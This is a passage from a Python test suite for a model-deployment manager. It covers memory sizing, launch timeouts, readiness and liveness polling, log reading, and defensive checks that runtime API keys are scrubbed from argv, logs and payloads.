            framework_overhead=1_073_741_824,
        ),
        usable_per_node=int(12 * GIB),
        headroom=int(9 * GIB),
        reason="fits",
        limiting_term="none",
        max_context_that_fits=88576,
        predicted_decode_tps=76.0,
        warnings=[],
    )

    manager = make_manager(tmp_path, registry=registry, probe=FakeProbe())
    try:
        dep = manager.launch(
            fx.AUDIO8_TTS_0_6B,
            fx.single_node_plan(fx.SPARK_01.node_id),
            small_fit,
            "sglang",
            4096,
            1,
        )
        assert wait_for(lambda: manager.adapter.launches)
        argv = manager.adapter.launches[-1]
        asked = float(argv[argv.index("--mem-fraction-static") + 1])
    finally:
        manager.close()

    # ~25% of the 12 GiB live allocatable. The old, buggy computation landed
    # exactly on MIN_UTILIZATION (0.05) for these real numbers -- asking this
    # much more is the fix, not noise.
    assert asked > 0.20, (
        "asked sglang for only %.3f -- looks like the old computation "
        "(device TOTAL, floored at 0.05), not the live allocatable" % asked
    )
    assert asked < 0.90
    assert dep.state is not None


def test_a_slow_download_does_not_shorten_the_engines_own_time_to_start(tmp_path):
    """Everything before the container (image, weights) is bounded by the
    launcher's timeout; the engine's is counted from its container starting.

    One clock for both stopped Nemotron 3 Super on 2026-12-15: 19 minutes of
    the half hour went to its download, and it was still loading when derate
    gave up and blamed the backend. The number in that sentence has to be the
    time the engine was given.
    """
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    adapter = FakeLauncher(registry)
    adapter.launch_delay = 0.6  # most of one budget, the way a download does
    probe = FakeProbe(healthy_by_default=False)
    manager = DeploymentManager(
        adapter,
        registry,
        state_dir=tmp_path,
        probe_fn=probe,
        autostart=False,
        ready_poll_interval_s=0.01,
        ready_timeout_s=1.0,
    )
    try:
        started = time.monotonic()
        deployment = manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256
        )
        assert wait_for(
            lambda: manager.get(deployment.deployment_id).state is S.FAILED,
            timeout=5.0,
        )
        elapsed = time.monotonic() - started
        assert 1.6 <= elapsed < 2.2, "LAUNCHING ran %.2fs" % elapsed
        assert "did not answer within 1s of its container starting" in manager.get(
            deployment.deployment_id
        ).last_error
    finally:
        manager.close()


def test_the_readiness_probe_is_given_a_timeout_it_can_be_held_to(tmp_path):
    """The one probe in the manager that used to have no timeout of its own.

    It took health.probe's 3.0s default across as many as three URLs --
    `/v1/models` first, then both HEALTH_PATHS -- so a bound-but-hanging port
    could spend 9s inside a loop whose caller asked to poll every 3. Every
    other probe site in the file either derives a timeout or passes one.
    """
    from backend.models.deploy.health import HEALTH_PATHS
    from backend.models.deploy.manager import MIN_PROBE_TIMEOUT_S

    manager = make_manager(tmp_path, ready_poll_interval_s=3.0)
    try:
        # The poll interval, shared out across the models read and the health
        # paths -- an iteration costs about what the caller asked to wait.
        assert manager._ready_probe_timeout() == pytest.approx(
            3.0 / (len(HEALTH_PATHS) + 1)
        )
        # Never zero, however short the caller made the poll.
        (tmp_path / "b").mkdir()
        impatient = make_manager(tmp_path / "b", ready_poll_interval_s=0.001)
        try:
            assert impatient._ready_probe_timeout() >= MIN_PROBE_TIMEOUT_S
        finally:
            impatient.close()
    finally:
        manager.close()


def test_the_launch_asks_the_nodes_for_liveness_on_every_poll(tmp_path):
    """`is_running` is one HTTP round trip to the node agents' workload
    tables, which `docker events` keeps -- cheap enough to ask on every poll,
    so an engine that dies during load is noticed within one poll rather
    than five (`READY_LIVENESS_EVERY`). Under the launcher this replaced it
    was a subprocess and an ssh, and was rationed to one check in five.
    """
    from backend.models.deploy.manager import READY_LIVENESS_EVERY

    assert READY_LIVENESS_EVERY == 1
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    adapter = FakeLauncher(registry)
    checks: list[str] = []
    inner = adapter.is_running

    def counted(workload_id, **kwargs):
        checks.append(workload_id)
        return inner(workload_id, **kwargs)

    adapter.is_running = counted
    probe = FakeProbe(healthy_by_default=False)
    manager = DeploymentManager(
        adapter,
        registry,
        state_dir=tmp_path,
        probe_fn=probe,
        autostart=False,
        ready_poll_interval_s=0.001,
        ready_timeout_s=5.0,
    )
    try:
        deployment = manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256
        )
        # Let the readiness loop run a while, then let it succeed.
        assert wait_for(lambda: probe.calls > 40, timeout=5.0)
        polls, shelled = probe.calls, len(checks)
        probe.healthy_by_default = True
        assert wait_for(
            lambda: manager.get(deployment.deployment_id).state is S.READY
        )
        # Checked on the first pass and on every pass after it.
        assert shelled >= 1
        assert shelled >= polls - 1, "%d liveness checks across %d polls" % (shelled, polls)
    finally:
        manager.close()


def test_a_serving_deployment_reads_its_log_live_rather_than_replaying_it(tmp_path):
    """The buffer stops at READY, so after that it is a recording.

    Answering "what is my backend logging" with a recording of how it started
    twenty minutes ago is worse than spending a bounded read on the truth --
    and it is exactly what happens if the buffer is preferred whenever it has
    anything in it. A deployment that FAILED is the exception: its buffer holds
    the death, and its container is usually gone, so a live read would come
    back empty and lose the only copy.
    """
    probe = FakeProbe(healthy_by_default=False)
    manager = make_manager(tmp_path, probe=probe)
    manager.adapter.log_tail = "INFO Starting to load model X..."
    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )

    # While it is launching, the buffer is what is being streamed: free, live,
    # and safe for a screen to poll.
    assert wait_for(lambda: manager.log_tail(dep.deployment_id)["source"] == "buffer")

    probe.healthy_by_default = True
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    # Now nothing is following it, so the answer comes from the node.
    manager.adapter.log_tail = "INFO this line only exists now"
    answer = manager.log_tail(dep.deployment_id)
    assert answer["source"] == "read"
    assert any("only exists now" in line for line in answer["lines"])
    manager.close()


def test_a_pure_data_parallel_plan_is_an_ordinary_launch_now():
    """sparkrun 0.2.40 could not bring up `tp*pp == 1, dp > 1` (its cluster
    path waited for a torch master port such a plan never binds). derate's own
    launcher starts every rank itself, so the shape is refused nowhere."""
    from backend.models.Drate_infrince.flags import sharding_refusal

    assert sharding_refusal("vllm", 1, 1, 2, 2) is None
    assert sharding_refusal("vllm", 2, 1, 2, 1) is None
    assert sharding_refusal("sglang", 1, 1, 1, 2) is None
    # A runtime that cannot shard still says so, whatever the launcher can do.
    assert "cannot shard" in sharding_refusal("tts", 1, 1, 1, 2)


# ==========================================================================
# Security: the runtime key (H3), the revision pin (M7), the container's
# privilege and per-model compile cache (M8).
# ==========================================================================

_SHA = "0123456789abcdef0123456789abcdef01234567"


def test_the_compile_cache_is_one_per_model():
    from backend.models.Drate_infrince.engines import spec_for
    from backend.models.Drate_infrince.flags import cache_env_for

    for runtime in ("vllm", "sglang"):
        spec = spec_for(runtime)
        a = dict(cache_env_for(spec, "org/model-a", "0.11.0"))
        b = dict(cache_env_for(spec, "org/model-b", "0.11.0"))
        assert a.keys() == b.keys()
        assert all(a[k] != b[k] for k in a)
    # The voice library is shared across models AND versions on purpose:
    # tests/unit/test_engine_commands.py pins that it is never versioned.
    tts = spec_for("tts")
    assert cache_env_for(tts, "a/b", "v1") == cache_env_for(tts, "c/d", "v2") == tts.cache_env


def test_the_manager_mints_a_key_the_payload_never_shows(tmp_path):
    from backend.serving.gateway.serialize import deployment_payload

    manager = make_manager(tmp_path)
    deployment = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "vllm", 4096, 8, revision=_SHA,
    )
    key = manager.runtime_api_key(deployment.deployment_id)
    assert key and len(key) == 64
    assert wait_for(lambda: manager.adapter.starts)
    head = manager.adapter.starts[-1][0]
    # In the container's env under the engine's own variable, never in argv.
    assert ("VLLM_API_KEY", key) in head.env
    assert key not in " ".join(head.argv)
    assert deployment.revision == _SHA
    assert key not in json.dumps(deployment_payload(deployment))
    assert key not in repr(deployment)
    # Two deployments, two keys.
    other = manager.launch(
        fx.AUDIO8_TTS_0_6B, fx.single_node_plan(), fx.fits(), "tts", 4096, 8,
    )
    assert manager.runtime_api_key(other.deployment_id) not in (None, key)
    manager.close()


def test_a_non_sha_revision_is_not_recorded_as_a_pin(tmp_path):
    manager = make_manager(tmp_path)
    deployment = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "vllm", 4096, 8, revision="main",
    )
    assert deployment.revision is None
    manager.close()


def test_the_key_and_revision_survive_a_restart(tmp_path):
    manager = make_manager(tmp_path)
    deployment = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "vllm", 4096, 8, revision=_SHA,
    )
    key = manager.runtime_api_key(deployment.deployment_id)
    assert wait_for(lambda: manager.get(deployment.deployment_id).backend_url)
    manager.close()
    again = make_manager(tmp_path)
    again.reconcile()
    assert wait_for(lambda: again.get(deployment.deployment_id) is not None)
    assert again.runtime_api_key(deployment.deployment_id) == key
    assert again.get(deployment.deployment_id).revision == _SHA
    again.close()


def test_launch_output_never_keeps_the_key(tmp_path):
    from backend.models.deploy.manager import _scrub_key

    class R:
        handle = {"runtime_api_key": "cd" * 32}

    line = "docker run -e VLLM_API_KEY=%s img" % ("cd" * 32)
    assert "cd" * 32 not in _scrub_key(R(), line)


@pytest.mark.parametrize("bad", [9, -1, "x", True])
def test_the_manager_refuses_speculative_tokens_out_of_range(tmp_path, bad):
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="speculative_tokens must be a whole number from 0 to 8."):
        manager.launch(
            fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "vllm", 4096, 8,
            speculative_tokens=bad,
        )
    assert manager.list() == []
    manager.close()


def test_the_manager_refuses_speculative_decoding_off_vllm(tmp_path):
    manager = make_manager(tmp_path)
    with pytest.raises(ValueError, match="only supported on the vllm runtime here"):
        manager.launch(
            fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "sglang", 4096, 8,
            speculative_tokens=2,
        )
    manager.close()


def test_speculative_tokens_reach_the_recipe_and_survive_the_store(tmp_path):
    from backend.models.deploy.store import decode, encode

    manager = make_manager(tmp_path)
    deployment = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "vllm", 4096, 8,
        speculative_tokens=3,
    )
    assert wait_for(lambda: manager.adapter.launches)
    assert any('"num_speculative_tokens": 3' in tok for tok in manager.adapter.launches[-1])
    raw = encode(deployment)
    assert decode(raw).speculative_tokens == 3
    raw.pop("speculative_tokens")
    assert decode(raw).speculative_tokens == 0
    manager.close()


def test_post_mortem_and_read_tail_scrub_the_runtime_key(tmp_path):
    """R-2: a runtime that prints its own key must not hand it to the reader."""
    probe = FakeProbe()
    manager = make_manager(tmp_path, probe=probe, poll_interval_s=0.01)
    dep = manager.launch(
        fx.QWEN3_30B_A3B, fx.single_node_plan(), fx.fits(), "vllm", 8192, 64
    )
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    key = manager.runtime_api_key(dep.deployment_id)
    assert key
    manager.adapter.log_tail = "server_args=ServerArgs(api_key='%s')" % key
    answer = manager.log_tail(dep.deployment_id)
    assert answer["source"] == "read", answer
    assert answer["lines"] and not any(key in ln for ln in answer["lines"])
    record = manager._records[dep.deployment_id]
    manager._post_mortem(record)
    assert "ServerArgs" in (record.deployment.last_error or "")
    assert key not in record.deployment.last_error


def test_shard_progress_regex_is_linear_on_a_hostile_line():
    """R-4: a long digit run must not stall the coordinator's loop."""
    import time as _time

    from backend.models.deploy.progress import from_runtime_log

    started = _time.perf_counter()
    from_runtime_log("Loading safetensors checkpoint shards " + "1" * 50_000, VLLM_MARKERS)
    assert _time.perf_counter() - started < 0.1
